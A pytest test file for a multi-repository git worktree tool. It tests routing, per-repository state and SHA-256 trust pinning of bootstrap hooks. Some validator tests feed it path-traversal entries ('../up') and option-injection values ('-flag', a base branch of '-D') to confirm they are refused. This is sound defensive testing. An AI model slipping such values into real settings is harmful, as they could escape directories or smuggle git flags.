"""One rack, several repositories: `repo.py` (one repository's facts) and
`repos.py` (the router the bridge mounts). Real git where git decides, in tmp."""

import json
import subprocess
from pathlib import Path

import pytest
from test_create import BootstrapLayout, bash_shebang_recorder, bootstrap_recorder, read_record

from worktree import hook_trust
from worktree import repo as repo_mod
from worktree import store as store_mod
from worktree.names import worktree_path_for
from worktree.repo import RepoHooks, parse_repo_settings, read_repo_hooks, repo_key, worktree_root_for
from worktree.repos import RepoRouter, repo_entries, resolve_repos


@pytest.fixture(autouse=True)
def isolated(monkeypatch, tmp_path):
    monkeypatch.setenv("WORKTREE_ROOT", str(tmp_path / "worktrees"))
    monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(tmp_path / "state" / "worktree-prs.json"))
    monkeypatch.delenv("WORKTREE_BASE_BRANCH", raising=False)


def git_repo(path: Path, branch: str = "main") -> Path:
    path.mkdir(parents=True)
    run = lambda *a: subprocess.run(["git", "-C", str(path), *a], check=True, capture_output=True)  # noqa: E731
    run("init", "-q", "-b", branch)
    run("-c", "user.name=t", "-c", "user.email=t@example.test", "commit", "-q", "--allow-empty", "-m", "first")
    return path.resolve()


class Context:
    def __init__(self, start_dir, settings=None):
        self.start_dir = str(start_dir)
        self.settings = settings
        self.lines: list[str] = []

    def log(self, line):
        self.lines.append(line)

    def plugin_settings(self, name):
        assert name == "worktree"
        return self.settings or {}


class StubUnit:
    """Stands in for `WorktreePlugin`: records what it was asked."""

    max_body_bytes = 65536

    def __init__(self, context, spec):
        self.spec, self.asked = spec, []

    def routes(self):
        return ["/plugin/worktree/state"]

    def busy_reasons(self):
        return ["creating worktree x"]

    def create_session(self, body, lineage):
        self.asked.append(("create_session", body, lineage))
        return 202, {"repo_key": self.spec.key}

    def create_status(self, branch):
        return f"{branch} in {self.spec.key}"

    def handle_get(self, subpath, query):
        self.asked.append(("GET", subpath))
        return 200, {"repo_key": self.spec.key}

    def handle_post(self, subpath, query, body):
        self.asked.append(("POST", subpath, body))
        return 202, {"repo_key": self.spec.key}


class TestOneRepository:
    def test_worktrees_live_under_the_repositorys_own_name(self, tmp_path):
        assert worktree_root_for(tmp_path / "my-app") == tmp_path / "worktrees" / "my-app"
        assert worktree_path_for("feat/x", worktree_root_for(tmp_path / "my-app")) == tmp_path / "worktrees" / "my-app" / "feat-x"

    def test_an_unsafe_directory_name_is_slugged(self, tmp_path):
        assert worktree_root_for(tmp_path / "My App!").name == "my-app"

    def test_the_key_tells_two_checkouts_of_one_name_apart(self, tmp_path):
        assert repo_key(tmp_path / "a" / "app") != repo_key(tmp_path / "b" / "app")
        assert repo_key(tmp_path / "a" / "app").startswith("app-")

    def test_no_tldrack_directory_reads_as_every_default(self, tmp_path):
        assert read_repo_hooks(tmp_path) == RepoHooks()

    def test_the_repository_names_its_hook_base_and_sparse_paths(self, tmp_path):
        (tmp_path / ".tldrack").mkdir()
        (tmp_path / ".tldrack" / "bootstrap.sh").write_text("true\n")
        (tmp_path / ".tldrack" / "worktree.json").write_text(
            json.dumps({"base": "trunk", "sparse_exclude": ["assets/big/", "assets/big"]})
        )
        hooks = read_repo_hooks(tmp_path)
        assert hooks.bootstrap == tmp_path / ".tldrack" / "bootstrap.sh"
        assert hooks.base == "trunk" and hooks.sparse_exclude == ("assets/big",)

    @pytest.mark.parametrize("bad", ["../up", "/abs/../x", "a/../b", "", 7, "-flag"])
    def test_a_sparse_entry_that_could_walk_out_is_dropped_and_named(self, bad):
        settings = parse_repo_settings(json.dumps({"sparse_exclude": [bad, "ok"]}))
        assert settings.sparse_exclude == ("ok",) and len(settings.errors) == 1

    def test_the_repository_names_the_ignored_files_that_may_go(self, tmp_path):
        (tmp_path / ".tldrack").mkdir()
        (tmp_path / ".tldrack" / "worktree.json").write_text(
            json.dumps({"rebuildable": ["uv.lock", ".tools/cache/", "../up", "*", "uv.lock"], "preserve": ["runs/", "../up"]})
        )
        hooks = read_repo_hooks(tmp_path)
        # A pattern is no name: `*` must never read as "everything may go".
        assert hooks.rebuildable == ("uv.lock", ".tools/cache") and hooks.preserve == ("runs",) and len(hooks.errors) == 3

    def test_a_broken_settings_file_is_a_note_not_a_crash(self):
        assert parse_repo_settings("{nope") == RepoHooks(errors=("worktree.json is not a JSON object",))
        assert parse_repo_settings(json.dumps({"base": "-D"})).errors == ("`base` is not a branch name",)

    def test_base_prefers_the_env_then_the_repository_then_main(self, monkeypatch, tmp_path):
        assert repo_mod.resolve_base_branch(RepoHooks(base="trunk")) == "trunk"
        monkeypatch.setenv("WORKTREE_BASE_BRANCH", "release")
        assert repo_mod.resolve_base_branch(RepoHooks(base="trunk")) == "release"

    def test_a_repository_without_main_starts_from_its_own_branch(self, tmp_path):
        main = git_repo(tmp_path / "legacy", branch="master")
        assert repo_mod.resolve_base_branch(RepoHooks(), main) == "master"
        assert repo_mod.resolve_base_branch(RepoHooks(), git_repo(tmp_path / "new")) == "main"


class TestReadRepoHooksBootstrap:
    """The legacy contract's first half: which file `read_repo_hooks` names as the
    hook. It only names; reading the bytes is `hook_trust.py`'s."""

    def hook_dir(self, tmp_path: Path) -> Path:
        directory = tmp_path / "main checkout" / ".tldrack"
        directory.mkdir(parents=True)
        return directory

    def test_a_plain_bash_file_with_no_shebang_is_named_under_the_given_checkout(self, tmp_path):
        script = self.hook_dir(tmp_path) / "bootstrap.sh"
        script.write_text(bootstrap_recorder(tmp_path / "record"))
        script.chmod(0o644)
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap == tmp_path / "main checkout" / ".tldrack" / "bootstrap.sh"

    def test_a_tldrack_directory_without_the_hook_names_none(self, tmp_path):
        self.hook_dir(tmp_path)
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap is None

    def test_a_directory_or_a_dangling_link_in_its_place_names_none(self, tmp_path):
        (self.hook_dir(tmp_path) / "bootstrap.sh").mkdir()
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap is None
        (tmp_path / "main checkout" / ".tldrack" / "bootstrap.sh").rmdir()
        (tmp_path / "main checkout" / ".tldrack" / "bootstrap.sh").symlink_to(tmp_path / "nowhere.sh")
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap is None

    def test_a_link_to_a_file_is_named_as_the_link(self, tmp_path):
        target = tmp_path / "elsewhere.sh"
        target.write_text("true\n")
        link = self.hook_dir(tmp_path) / "bootstrap.sh"
        link.symlink_to(target)
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap == link

    def test_an_oversized_hook_is_still_named_and_reads_as_no_digest(self, tmp_path):
        script = self.hook_dir(tmp_path) / "bootstrap.sh"
        script.write_bytes(b"#" * hook_trust.HOOK_MAX_BYTES + b"\n")
        hooks = read_repo_hooks(tmp_path / "main checkout")
        assert hooks.bootstrap == script
        assert hook_trust.status(tmp_path / "main checkout", hooks.bootstrap) == {
            "sha256": None,
            "trusted": False,
            "hook": ".tldrack/bootstrap.sh",
            "mode": "bash",
            "pin": None,
            "executable": None,
        }

    def test_a_broken_settings_file_keeps_the_hook(self, tmp_path):
        directory = self.hook_dir(tmp_path)
        (directory / "bootstrap.sh").write_text("true\n")
        (directory / "worktree.json").write_text("{nope")
        hooks = read_repo_hooks(tmp_path / "main checkout")
        assert hooks.bootstrap == directory / "bootstrap.sh" and hooks.errors == ("worktree.json is not a JSON object",)

    def test_the_extensionless_entry_is_named_when_it_is_alone(self, tmp_path):
        script = self.hook_dir(tmp_path) / "bootstrap"
        script.write_text("#!/bin/sh\ntrue\n")
        hooks = read_repo_hooks(tmp_path / "main checkout")
        assert hooks.bootstrap == script and hooks.bootstrap_ignored is None

    def test_an_entry_without_its_execute_bit_is_still_named(self, tmp_path):
        # Named, so the readout and the note can say why it will not run.
        script = self.hook_dir(tmp_path) / "bootstrap"
        script.write_text("#!/bin/sh\ntrue\n")
        script.chmod(0o644)
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap == script

    def test_with_both_the_legacy_hook_wins_and_the_entry_is_named_ignored(self, tmp_path):
        directory = self.hook_dir(tmp_path)
        (directory / "bootstrap").write_text("#!/bin/sh\ntrue\n")
        (directory / "bootstrap.sh").write_text("true\n")
        (directory / "worktree.json").write_text("{nope")
        hooks = read_repo_hooks(tmp_path / "main checkout")
        assert hooks.bootstrap == directory / "bootstrap.sh" and hooks.bootstrap_ignored == directory / "bootstrap"
        assert hooks.errors == ("worktree.json is not a JSON object",)

    def test_a_legacy_name_that_is_no_file_leaves_the_entry_selected(self, tmp_path):
        directory = self.hook_dir(tmp_path)
        (directory / "bootstrap.sh").mkdir()
        (directory / "bootstrap").write_text("#!/bin/sh\ntrue\n")
        hooks = read_repo_hooks(tmp_path / "main checkout")
        assert hooks.bootstrap == directory / "bootstrap" and hooks.bootstrap_ignored is None

    def test_an_entry_that_is_a_directory_names_none(self, tmp_path):
        (self.hook_dir(tmp_path) / "bootstrap").mkdir()
        assert read_repo_hooks(tmp_path / "main checkout").bootstrap is None


class TestBootstrapIsANoteInCreateAndSync:
    """`wt create` and `wt sync` with real git and real Bash: a failed or untrusted
    hook is a note in the body, never a refused create or a failed sync."""

    def layout(self, tmp_path: Path) -> BootstrapLayout:
        return BootstrapLayout(
            main=git_repo(tmp_path / "main checkout"),
            worktree=tmp_path / "worktrees dir" / "feat-x",
            bridge_cwd=tmp_path,
            record=tmp_path / "the record.txt",
        )

    def test_a_failing_hook_is_a_note_on_create_and_on_sync(self, tmp_path):
        from worktree import cli

        lay = self.layout(tmp_path)
        lay.write_hook(bootstrap_recorder(lay.record, exit_code=5, stderr="no deps to link"))

        code, body = cli.create("feat/x", repo_root=lay.main, root=lay.worktree.parent, base="main")
        assert code == 0 and body["action"] == cli.ACTION_NEW and body["bootstrap_error"] == "no deps to link"
        assert Path(body["path"]) == lay.worktree and lay.worktree.is_dir()
        record = read_record(lay.record)
        assert (record["arg1"], record["arg2"]) == (str(lay.worktree), str(lay.main))

        lay.record.unlink()
        subprocess.run(
            [
                "git",
                "-C",
                str(lay.main),
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@example.test",
                "commit",
                "-q",
                "--allow-empty",
                "-m",
                "more",
            ],
            check=True,
            capture_output=True,
        )
        code, body = cli.sync("feat/x", repo_root=lay.main)
        assert code == 0 and body["status"] == "merged" and body["merged"] == 1
        assert body["bootstrap_error"] == "no deps to link"
        record = read_record(lay.record)
        assert Path(record["arg1"]).resolve() == lay.worktree.resolve() and record["arg2"] == str(lay.main)

    def test_an_untrusted_hook_is_a_note_and_never_runs(self, tmp_path):
        from worktree import cli

        lay = self.layout(tmp_path)
        lay.write_hook(bootstrap_recorder(lay.record), pin=False)
        code, body = cli.create("feat/x", repo_root=lay.main, root=lay.worktree.parent, base="main")
        assert code == 0 and "not trusted yet" in body["bootstrap_error"]
        assert read_record(lay.record) is None


class TestExecutableHookInCreateAndSync:
    """The same doors with `.tldrack/bootstrap`: `wt create`, `wt sync` and the
    rack's create worker each select it, check its executable pin and run it."""

    def layout(self, tmp_path: Path) -> BootstrapLayout:
        return BootstrapLayout(
            main=git_repo(tmp_path / "main checkout"),
            worktree=tmp_path / "worktrees dir" / "feat-x",
            bridge_cwd=tmp_path,
            record=tmp_path / "the record.txt",
        )

    def commit(self, main: Path) -> None:
        subprocess.run(
            ["git", "-C", str(main), "-c", "user.name=t", "-c", "user.email=t@example.test"]
            + ["commit", "-q", "--allow-empty", "-m", "more"],
            check=True,
            capture_output=True,
        )

    def test_a_pinned_executable_runs_on_create_and_on_sync(self, tmp_path):
        from worktree import cli

        lay = self.layout(tmp_path)
        lay.write_exec_hook(bash_shebang_recorder(lay.record))
        code, body = cli.create("feat/x", repo_root=lay.main, root=lay.worktree.parent, base="main")
        assert code == 0 and body["bootstrap_error"] is None
        record = read_record(lay.record)
        assert (record["arg1"], record["arg2"]) == (str(lay.worktree), str(lay.main))
        assert Path(record["self"]).suffix == ""  # its own program, not `/bin/bash <copy>.sh`

        lay.record.unlink()
        self.commit(lay.main)
        code, body = cli.sync("feat/x", repo_root=lay.main)
        assert code == 0 and body["status"] == "merged" and body["bootstrap_error"] is None
        assert read_record(lay.record)["arg2"] == str(lay.main)

    def test_a_failing_executable_is_a_note_on_create_and_on_sync(self, tmp_path):
        from worktree import cli

        lay = self.layout(tmp_path)
        lay.write_exec_hook(bash_shebang_recorder(lay.record, exit_code=4, stderr="no deps to link"))
        code, body = cli.create("feat/x", repo_root=lay.main, root=lay.worktree.parent, base="main")
        assert code == 0 and body["bootstrap_error"] == "no deps to link"
        self.commit(lay.main)
        code, body = cli.sync("feat/x", repo_root=lay.main)
        assert code == 0 and body["bootstrap_error"] == "no deps to link"

    def test_a_bash_pin_of_the_same_bytes_does_not_run_it_on_create(self, tmp_path):
        from worktree import cli

        lay = self.layout(tmp_path)
        body = bash_shebang_recorder(lay.record)
        lay.write_hook(body)  # pinned under the legacy name, then renamed
        lay.script.rename(lay.exec_script)
        lay.exec_script.chmod(0o755)
        code, out = cli.create("feat/x", repo_root=lay.main, root=lay.worktree.parent, base="main")
        assert code == 0 and "trusted only to run with /bin/bash" in out["bootstrap_error"]
        assert read_record(lay.record) is None

    def test_claude_codes_worktree_create_hook_runs_it_and_prints_only_the_path(self, monkeypatch, tmp_path, capsys):
        import io

        from worktree import cli

        lay = self.layout(tmp_path)
        lay.write_exec_hook(bash_shebang_recorder(lay.record, exit_code=2, stderr="hook door note"))
        monkeypatch.setenv("WORKTREE_ROOT", str(lay.worktree.parent.parent))
        monkeypatch.setattr("sys.stdin", io.StringIO(json.dumps({"name": "feat-x", "cwd": str(lay.main)})))
        assert cli.main(["hook-create"]) == 0
        out, err = capsys.readouterr()
        made = repo_mod.worktree_root_for(lay.main) / "feat-x"
        assert out == cli.hook_create_output(made) + "\n" and "wt: bootstrap: hook door note" in err
        assert read_record(lay.record)["arg1"] == str(made)

    def test_the_racks_create_runs_it_under_the_profile_env(self, monkeypatch, tmp_path):
        from worktree import create as create_mod
        from worktree.plugin import WorktreePlugin

        lay = self.layout(tmp_path)
        lay.write_exec_hook(bash_shebang_recorder(lay.record, exit_code=6, stderr="rack note"))
        context = Context(lay.main)
        plugin = WorktreePlugin(context, repo_mod.repo_spec(lay.main))
        monkeypatch.setattr(create_mod, "spawn_session", lambda *_a, **_k: (200, {"created": True}))
        plugin._create_worker(lay.worktree, "feat/x", "wt-feat-x", "/bin/true", "")
        record = read_record(lay.record)
        assert (record["arg1"], record["arg2"]) == (str(lay.worktree), str(lay.main))
        assert any("created 'feat/x'" in line and "(rack note)" in line for line in context.lines)


class TestKeyedState:
    def test_each_repository_has_its_own_state_directory(self, tmp_path):
        one, two = store_mod.resolve_store_path("app-1"), store_mod.resolve_store_path("app-2")
        assert one.parent != two.parent and one.name == two.name == "worktree-prs.json"
        assert one.parent.parent.name == "worktree"

    def test_the_unkeyed_state_is_copied_once_and_kept(self, tmp_path):
        unkeyed = tmp_path / "state"
        unkeyed.mkdir()
        (unkeyed / "worktree-prs.json").write_text('{"version": 1, "rows": {}}')
        (unkeyed / "worktree-task-groups.sqlite").write_bytes(b"db")
        keyed = store_mod.resolve_store_path("app-1")
        assert sorted(store_mod.adopt_unkeyed_state(keyed)) == ["worktree-prs.json", "worktree-task-groups.sqlite"]
        assert (keyed.parent / "worktree-task-groups.sqlite").read_bytes() == b"db"
        assert (unkeyed / "worktree-prs.json").exists()  # copied, not moved
        (unkeyed / "worktree-prs.json").write_text("newer, but not this repository's any more")
        assert store_mod.adopt_unkeyed_state(keyed) == []  # never a second time

    def test_an_unkeyed_path_adopts_nothing(self):
        assert store_mod.adopt_unkeyed_state(store_mod.resolve_store_path()) == []


class TestWhichRepositories:
    def test_unset_is_the_start_directory(self):
        assert repo_entries(None, "/start") == ([("/start", None)], [])

    def test_paths_and_labelled_objects(self):
        entries, refused = repo_entries(["/a", {"path": "/b", "label": "  Bee   app "}, 3, {"label": "x"}], "/s")
        assert entries == [("/a", None), ("/b", "Bee app")]
        assert [r["reason"] for r in refused] == ["not a path or a {path, label} object"] * 2

    def test_not_a_list_falls_back_to_the_start_directory(self):
        entries, refused = repo_entries("/a", "/start")
        assert entries == [("/start", None)] and refused[0]["reason"] == "`repos` is not a list"

    def test_a_worktree_names_its_main_checkout_and_duplicates_are_refused(self, tmp_path):
        main = git_repo(tmp_path / "app")
        subprocess.run(
            ["git", "-C", str(main), "worktree", "add", "-q", "-b", "side", str(tmp_path / "side")],
            check=True,
            capture_output=True,
        )
        specs, refused = resolve_repos([str(tmp_path / "side"), str(main)], str(tmp_path))
        assert [spec.root for spec in specs] == [main]
        assert refused == [{"entry": str(main), "reason": "the same repository twice"}]

    def test_not_a_checkout_and_a_name_clash_are_refused_with_reasons(self, tmp_path):
        first, second = git_repo(tmp_path / "a" / "app"), git_repo(tmp_path / "b" / "app")
        specs, refused = resolve_repos([str(first), str(tmp_path / "plain"), str(second)], str(tmp_path))
        assert [spec.root for spec in specs] == [first]
        assert refused[0]["reason"] == "not a git checkout"
        assert refused[1]["reason"].startswith("another repository is also named 'app'")


class TestRouter:
    def router(self, tmp_path, settings=None, start=None):
        self.one, self.two = git_repo(tmp_path / "one"), git_repo(tmp_path / "two")
        context = Context(start or self.one, settings)
        return RepoRouter(context, build_unit=StubUnit), context

    def test_unset_serves_the_start_directory_alone(self, tmp_path):
        router, _context = self.router(tmp_path)
        _status, body = router.handle_get("/repos", {})
        assert [r["label"] for r in body["repos"]] == ["one"] and body["repos"][0]["default"] is True

    def test_the_first_configured_repository_answers_a_request_that_names_none(self, tmp_path):
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "two"), str(tmp_path / "one")]})
        _status, body = router.handle_get("/state", {})
        assert body["repo_key"] == repo_key(self.two)

    def test_repo_by_key_by_path_and_by_a_path_inside_a_worktree(self, tmp_path):
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        key_two = repo_key(self.two)
        assert router.handle_get("/state", {"repo": [key_two]})[1]["repo_key"] == key_two
        assert router.handle_post("/create", {}, {"repo": str(self.two / "src"), "branch": "x"})[1]["repo_key"] == key_two
        inside = worktree_root_for(self.two) / "feat-x" / "deep"
        assert router.handle_get("/state", {"repo": [str(inside)]})[1]["repo_key"] == key_two

    def test_a_hand_made_tree_outside_the_worktree_root_routes_to_its_repository(self, tmp_path):
        """`git worktree add` by hand, anywhere (an agent's own `.claude/worktrees/x`): git names its main checkout."""
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        spike = tmp_path / "elsewhere" / "spike"
        subprocess.run(["git", "worktree", "add", "-q", "-b", "spike", str(spike)], cwd=self.two, check=True)
        key_two = repo_key(self.two)
        assert router.handle_get("/state", {"repo": [str(spike)]})[1]["repo_key"] == key_two
        assert router.handle_post("/pr", {}, {"repo": str(spike / "a.py"), "branch": "spike"})[1]["repo_key"] == key_two
        stranger = git_repo(tmp_path / "three")
        assert router.handle_get("/state", {"repo": [str(stranger)]})[0] == 404, "a repository nobody configured"

    def test_a_session_the_bridge_starts_goes_to_the_repository_it_names(self, tmp_path):
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        key, body, lineage = repo_key(self.two), {"repo": repo_key(self.two), "branch": "x"}, {"id": "job-id"}
        assert router.create_session(body, lineage) == (202, {"repo_key": key})
        assert router.create_status(key, "x") == f"x in {key}"
        assert router.create_session({**body, "repo": "nope"}, lineage)[0] == 404
        assert router.create_status("nope", "x") is None

    def test_an_unknown_repository_is_a_404_that_lists_the_keys(self, tmp_path):
        router, _context = self.router(tmp_path)
        status, body = router.handle_get("/state", {"repo": ["nope"]})
        assert status == 404 and body["repos"] == [repo_key(self.one)]
        assert router.handle_post("/create", {}, {"repo": 7})[0] == 400
        assert router.handle_get("/state", {"repo": ["relative/path"]})[0] == 404

    def test_routes_add_repos_and_busy_names_the_repository_when_there_are_two(self, tmp_path):
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        assert router.routes()[-1] == "/plugin/worktree/repos"
        assert router.busy_reasons() == ["one: creating worktree x", "two: creating worktree x"]

    def test_repos_reports_what_was_skipped(self, tmp_path):
        router, context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "nothing")]})
        body = router.handle_get("/repos", {})[1]
        assert body["skipped"][0]["reason"] == "not a git checkout"
        assert any("skipped repository" in line for line in context.lines)

    def test_the_start_repositorys_unkeyed_state_moves_with_it(self, tmp_path):
        unkeyed = tmp_path / "state"
        unkeyed.mkdir()
        (unkeyed / "worktree-ship.json").write_text("{}")
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "two"), str(tmp_path / "one")]})
        keyed_one = store_mod.resolve_store_path(repo_key(self.one)).parent
        keyed_two = store_mod.resolve_store_path(repo_key(self.two)).parent
        assert (keyed_one / "worktree-ship.json").exists() and not keyed_two.exists()

    def test_the_pull_requests_of_every_repository_and_one_that_fails_costs_the_others_nothing(self, tmp_path):
        router, context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        (_, first), (_, second) = router._units
        first.worked_pulls = lambda *, watch: 1 / 0
        second.worked_pulls = lambda *, watch: [{"url": "https://github.com/o/two/pull/1", "watched": watch}]
        assert router.worked_pulls(watch=True) == [{"url": "https://github.com/o/two/pull/1", "watched": True}]
        assert router.worked_pulls()[0]["watched"] is False
        assert any("could not say its pull requests" in line for line in context.lines)

    def test_no_repository_anywhere_still_mounts(self, tmp_path):
        plain = tmp_path / "plain"
        plain.mkdir()
        router = RepoRouter(Context(plain), build_unit=StubUnit)
        assert router.handle_get("/state", {})[0] == 200

    def test_a_merge_reaches_the_repository_it_was_made_in_and_no_other(self, tmp_path):
        router, _context = self.router(tmp_path, {"repos": [str(tmp_path / "one"), str(tmp_path / "two")]})
        told: list = []
        for spec, unit in router._units:
            unit.pull_request_merged = lambda url, label=spec.label: told.append((label, url))
        router.pull_request_merged("https://github.com/o/two/pull/7", repo_key(self.two))
        router.pull_request_merged("https://github.com/o/one/pull/7")
        router.pull_request_merged("https://github.com/o/gone/pull/7", "gone-00000000")
        assert told == [("two", "https://github.com/o/two/pull/7"), ("one", "https://github.com/o/one/pull/7")]

    def test_a_host_without_the_settings_seam_is_the_start_directory(self, tmp_path):
        class Bare:
            start_dir = str(git_repo(tmp_path / "solo"))

            def log(self, _line):
                pass

        router = RepoRouter(Bare(), build_unit=StubUnit)
        assert [r["label"] for r in router.handle_get("/repos", {})[1]["repos"]] == ["solo"]


class TestAMixedList:
    """The operator's case: `repos` names several directories and one is not a git checkout. Real
    units on real git; the harbor sweeps inline and no background worker starts."""

    @staticmethod
    def quiet_unit(context, spec):
        from worktree.harbor import BRANCHES_TTL_SECONDS, HarborCache
        from worktree.plugin import WorktreePlugin

        unit = WorktreePlugin(context, spec)
        unit._start_background = lambda _target, _name=None: None
        unit._harbor = HarborCache(unit._harbor_runner, BRANCHES_TTL_SECONDS, start_thread=lambda target: target())
        return unit

    def router(self, tmp_path):
        self.one, self.two = git_repo(tmp_path / "one"), git_repo(tmp_path / "two")
        self.plain = tmp_path / "notes"
        self.plain.mkdir()
        settings = {"repos": [str(self.one), str(self.plain), str(self.two)]}
        return RepoRouter(Context(self.one, settings), build_unit=self.quiet_unit)

    def test_the_saved_pull_requests_are_those_of_the_one_repository_with_that_key_and_reading_them_asks_nobody(self, tmp_path):
        router = self.router(tmp_path)
        keys = [row["key"] for row in router.handle_get("/repos", {})[1]["repos"]]
        for place, (_spec, unit) in enumerate(router._units):
            unit._pr_index.replace({f"work-{place}": {"number": place}}, 5.0)
            unit._refresh_pr_index = None  # to call it is an error
        assert [list(router.pull_request_index(key).snapshot()[1]) for key in keys] == [["work-0"], ["work-1"]]
        assert router.pull_request_index("nothing-00000000") is None
        assert router.pull_request_index(keys[0][:-1]) is None, "part of a key is another repository"

    def test_the_plain_directory_is_skipped_with_its_reason_and_never_listed(self, tmp_path):
        from worktree.names import display_path

        body = self.router(tmp_path).handle_get("/repos", {})[1]
        assert [entry["label"] for entry in body["repos"]] == ["one", "two"]
        assert body["skipped"] == [{"entry": display_path(self.plain), "reason": "not a git checkout"}]

    def test_the_other_repositories_answer_branches_as_usual(self, tmp_path):
        router = self.router(tmp_path)
        for main in (self.one, self.two):
            query = {"repo": [repo_key(main)]}
            router.handle_get("/branches", query)  # the cold poll: the inline sweep lands the document
            status, body = router.handle_get("/branches", query)
            assert status == 200 and body["status"] == "ready" and body["git_ok"] is True
            assert body["repo_key"] == repo_key(main) and [row["branch"] for row in body["branches"]] == ["main"]

    def test_a_request_naming_the_skipped_directory_is_a_4xx_in_one_sentence(self, tmp_path):
        from worktree.names import display_path

        router = self.router(tmp_path)
        for named in (str(self.plain), display_path(self.plain), str(self.plain / "todo.txt")):
            for status, body in (
                router.handle_get("/branches", {"repo": [named]}),
                router.handle_get("/state", {"repo": [named]}),
                router.handle_post("/fetch", {}, {"repo": named}),
                router.handle_post("/delete-branch", {}, {"repo": named, "branch": "main"}),
            ):
                assert 400 <= status < 500, (named, status)
                assert isinstance(body["error"], str) and "\n" not in body["error"] and "Traceback" not in body["error"]


class TestThePluginInARepository:
    """The real `WorktreePlugin` behind the router: its root, base and state are the repository's."""

    def test_state_names_the_repository_and_gh(self, tmp_path, monkeypatch):
        main = git_repo(tmp_path / "app", branch="trunk")
        router = RepoRouter(Context(main))
        status, body = router.handle_get("/state", {})
        assert status == 200
        assert body["root"] == str(tmp_path / "worktrees" / "app") and body["base"] == "trunk"
        assert body["repo_key"] == repo_key(main) and isinstance(body["capabilities"]["gh"], bool)

    def test_a_session_of_another_repository_is_not_selected(self, tmp_path, monkeypatch):
        from worktree import create as create_mod
        from worktree.plugin import WorktreePlugin

        main = git_repo(tmp_path / "app")
        plugin = WorktreePlugin(Context(main), repo_mod.repo_spec(main))
        monkeypatch.setattr(create_mod, "session_exists", lambda _n: True)
        monkeypatch.setattr(create_mod, "session_home", lambda _n: str(tmp_path / "worktrees" / "other" / "fix"))
        monkeypatch.setattr(create_mod, "tool_found", lambda _n: True)
        monkeypatch.setattr(
            plugin, "_launch_for", lambda _p: ({"profile": "claude", "kind": "claude", "cli_bin": "/bin/true"}, None)
        )
        status, body = plugin.handle_post("/create", {}, {"branch": "fix"})
        assert status == 409 and "outside this repository's worktrees" in body["error"]


class TestTrustingAHook:
    def repo_with_hook(self, tmp_path, body="true\n"):
        main = git_repo(tmp_path / "app")
        (main / ".tldrack").mkdir()
        (main / ".tldrack" / "bootstrap.sh").write_text(body)
        return main

    def test_repos_shows_the_digest_and_the_route_pins_it(self, tmp_path):
        from worktree import hook_trust

        main = self.repo_with_hook(tmp_path)
        router = RepoRouter(Context(main))
        row = router.handle_get("/repos", {})[1]["repos"][0]
        assert row["bootstrap"] is True and row["bootstrap_trusted"] is False
        assert row["bootstrap_sha256"] == hook_trust.digest_of(b"true\n")
        assert router.handle_post("/trust-hook", {}, {"sha256": "0" * 64})[0] == 409
        status, body = router.handle_post("/trust-hook", {}, {"sha256": row["bootstrap_sha256"]})
        assert status == 200 and body["trusted"] is True
        assert router.handle_get("/repos", {})[1]["repos"][0]["bootstrap_trusted"] is True

    def test_repos_names_an_executable_hook_and_the_route_takes_only_its_exec_pin(self, tmp_path):
        from worktree import hook_trust

        main = git_repo(tmp_path / "app")
        (main / ".tldrack").mkdir()
        (main / ".tldrack" / "bootstrap").write_text("#!/bin/sh\ntrue\n")
        (main / ".tldrack" / "bootstrap").chmod(0o755)
        digest = hook_trust.digest_of(b"#!/bin/sh\ntrue\n")
        router = RepoRouter(Context(main))
        row = router.handle_get("/repos", {})[1]["repos"][0]
        assert row["bootstrap"] is True and row["bootstrap_sha256"] == digest and row["bootstrap_trusted"] is False
        assert row["bootstrap_hook"] == ".tldrack/bootstrap" and row["bootstrap_mode"] == "exec"
        assert row["bootstrap_pin"] == f"exec:{digest}" and row["bootstrap_executable"] is True
        assert "bootstrap_ignored" not in row

        status, body = router.handle_post("/trust-hook", {}, {"sha256": digest})  # the bare digest is a Bash pin
        assert status == 409 and f"exec:{digest}" in body["error"]
        status, body = router.handle_post("/trust-hook", {}, {"sha256": row["bootstrap_pin"]})
        assert status == 200 and body["trusted"] is True
        assert router.handle_get("/repos", {})[1]["repos"][0]["bootstrap_trusted"] is True
        assert hook_trust.pinned(main) == f"exec:{digest}"

    def test_repos_names_the_entry_a_legacy_hook_shadows(self, tmp_path):
        main = self.repo_with_hook(tmp_path)
        (main / ".tldrack" / "bootstrap").write_text("#!/bin/sh\ntrue\n")
        row = RepoRouter(Context(main)).handle_get("/repos", {})[1]["repos"][0]
        assert row["bootstrap_hook"] == ".tldrack/bootstrap.sh" and row["bootstrap_mode"] == "bash"
        assert row["bootstrap_pin"] == row["bootstrap_sha256"] and row["bootstrap_ignored"] == ".tldrack/bootstrap"

    def test_wt_trust_shows_an_executable_hook_and_pins_it_by_its_exec_pin(self, tmp_path, capsys):
        from worktree import cli, hook_trust

        main = git_repo(tmp_path / "app")
        (main / ".tldrack").mkdir()
        script = main / ".tldrack" / "bootstrap"
        script.write_text("#!/bin/sh\necho hi\n")
        script.chmod(0o644)
        pin = "exec:" + hook_trust.digest_of(b"#!/bin/sh\necho hi\n")
        assert cli.main(["--cwd", str(main), "trust"]) == 0
        out, err = capsys.readouterr()
        assert out == pin + "\n"
        assert ".tldrack/bootstrap — will run as its own program, by its #! line" in err and "echo hi" in err
        assert "not executable" in err and f"NOT trusted. To run it on every new worktree: wt trust {pin}" in err

        assert cli.main(["--cwd", str(main), "trust", pin.removeprefix("exec:")]) == 1
        assert "will run with /bin/bash" in capsys.readouterr().err
        assert cli.main(["--cwd", str(main), "trust", pin]) == 0
        assert hook_trust.pinned(main) == pin
        script.chmod(0o755)
